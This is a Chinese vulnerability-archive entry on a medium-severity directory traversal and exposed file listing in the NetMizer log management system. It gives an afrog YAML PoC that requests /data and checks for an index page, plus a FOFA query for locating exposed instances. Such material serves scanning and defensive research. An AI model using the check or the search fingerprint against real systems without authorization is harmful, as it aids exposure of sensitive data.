---
title: 'netmizer-log-management-data-directory-traversal: NetMizer 日志管理系统 data 目录遍历漏洞'
cve: ''
severity: 中危
type: ''
vendor: ''
product: NetMizer日志管理系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/netmizer-log-management-data-directory-traversal.yaml
biupoc_url: https://poc.biu.life/ti/fU8zBUCLN4CE8XzNsQO6QL0JeWz-lAM1j67QIJQUoEBZocvmIVMYS4TJ2k8kfGTJqPZfEJHwjtAgYZp07UurZ7U6sCMHX1AFETFdJUJ_akgEHeBE6xOAtz7r1TtrRdWr8uBZstxTN8yYWQQYMhZ8H33gl1J23INqlSZ18A
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/NetMizer-%E6%97%A5%E5%BF%97%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F-data-%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%BC%8F%E6%B4%9E.md
- https://github.com/Kento-Sec/poc/blob/master/NetMizer%E6%97%A5%E5%BF%97%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9Fdata%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%BC%8F%E6%B4%9E.py
- https://cn-sec.com/archives/3882068.html
- https://github.com/zeroChen00/exp-poc/blob/main/NetMizer%E6%97%A5%E5%BF%97%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E5%AD%98%E5%9C%A8%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/jswz/netmizer-data-manage-dirlist-node-directory-traversal.html
---

# netmizer-log-management-data-directory-traversal: NetMizer 日志管理系统 data 目录遍历漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/fU8zBUCLN4CE8XzNsQO6QL0JeWz-lAM1j67QIJQUoEBZocvmIVMYS4TJ2k8kfGTJqPZfEJHwjtAgYZp07UurZ7U6sCMHX1AFETFdJUJ_akgEHeBE6xOAtz7r1TtrRdWr8uBZstxTN8yYWQQYMhZ8H33gl1J23INqlSZ18A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：NetMizer日志管理系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

北京灵州网络技术有限公司NetMizer日志管理系统存在目录遍历漏洞，由于 /data 控制不严格，攻击者可利用该漏洞获取敏感信息。fofa: title="NetMizer 日志管理系统"

## PoC

```yaml
id: netmizer-log-management-data-directory-traversal

info:
  name: NetMizer 日志管理系统 data 目录遍历漏洞
  author: zan8in
  severity: medium
  description: |-
    北京灵州网络技术有限公司NetMizer日志管理系统存在目录遍历漏洞，由于 /data 控制不严格，攻击者可利用该漏洞获取敏感信息。
    fofa: title="NetMizer 日志管理系统"
  tags: netmizer,traversal
  created: 2025/03/19

rules:
  r0:
    request:
      method: GET
      path: /data
    expression: response.status == 200 && response.body.bcontains(b'Index of /data') && response.body.bcontains(b'Parent Directory')
expression: r0()
```

独立文件：[`pocs/2025/2025_netmizer-log-management-data-directory-traversal-netmizer-日志管理系统-data-目录遍历漏洞.yaml`](../../pocs/2025/2025_netmizer-log-management-data-directory-traversal-netmizer-日志管理系统-data-目录遍历漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/netmizer-log-management-data-directory-traversal.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/NetMizer-%E6%97%A5%E5%BF%97%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F-data-%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%BC%8F%E6%B4%9E.md
- https://github.com/Kento-Sec/poc/blob/master/NetMizer%E6%97%A5%E5%BF%97%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9Fdata%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%BC%8F%E6%B4%9E.py
- https://cn-sec.com/archives/3882068.html
- https://github.com/zeroChen00/exp-poc/blob/main/NetMizer%E6%97%A5%E5%BF%97%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E5%AD%98%E5%9C%A8%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/jswz/netmizer-data-manage-dirlist-node-directory-traversal.html
